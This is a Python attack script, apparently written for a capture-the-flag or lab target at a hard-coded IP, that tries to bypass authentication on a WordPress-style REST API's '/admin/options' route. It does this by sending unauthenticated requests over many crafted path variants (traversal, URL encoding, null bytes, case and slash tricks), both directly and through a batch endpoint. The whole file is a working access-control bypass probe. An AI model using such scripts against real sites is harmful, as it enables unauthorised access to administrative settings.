# -*- coding: utf-8 -*-
"""Hypothesis: route = strpos(path,'admin/options'); auth = strpos(path,'/admin/options').
Find a path containing 'admin/options' but WITHOUT '/admin/options'."""
import requests, json, re

B = "http://110.42.47.164:32092"
PRE = "/lp-json/lp/v2"

def batch(paths, cookies=None):
    body = {"requests": [{"path": p} for p in paths]}
    for _ in range(3):
        try:
            r = requests.post(B + PRE + "/batch", json=body, cookies=cookies, timeout=20,
                              allow_redirects=False)
            return r
        except Exception:
            pass
    return None

BASE = PRE + "/admin/options"
CANDS = [
    BASE,
    PRE + "Xadmin/options",
    PRE + "-admin/options",
    PRE + ".admin/options",
    PRE + "_admin/options",
    PRE + "admin/options",
    PRE + "/xadmin/options",
    PRE + "/../admin/options",
    PRE + "admin/optionsx",
    PRE + "admin/option",
    PRE + "admin/options/",
    PRE + "//admin/options",
    PRE + "\\admin/options",
    PRE + "admin\\/options",
    PRE + "ADMIN/OPTIONS",
    PRE + "admin%2Foptions",
    PRE + "ad%6din/options",
    PRE + "adm%00in/options",
    PRE + "admin/options%00",
    PRE + "admin/options?x=1",
    "/lp-json/lp/v2" + "admin/options",
    "/lp-json/lp/v2" + "/./admin/options",
    "/lp-json/lp/v2/" + "x" + "admin/options",
]

print("=== direct GET each candidate (no auth)")
for p in CANDS:
    for _ in range(2):
        try:
            r = requests.get(B + p, timeout=15, allow_redirects=False)
            break
        except Exception:
            r = None
    if r is None:
        print("  %-46s FAILED" % p); continue
    body = re.sub(r"\s+", " ", r.text)[:110]
    print("  %-46s %s len=%-6d %s" % (p, r.status_code, len(r.content), body))

print("\n=== same via batch (each alone)")
for p in CANDS:
    r = batch([p])
    if r is None:
        print("  %-46s BATCH FAILED" % p); continue
    try:
        d = r.json()
        st = [x.get("status") for x in d["responses"]]
        bd = [json.dumps(x.get("body"), ensure_ascii=False)[:90] for x in d["responses"]]
        print("  %-46s -> %s %s" % (p, st, bd))
    except Exception:
        print("  %-46s -> RAW %s %s" % (p, r.status_code, re.sub(r"\s+", " ", r.text)[:100]))
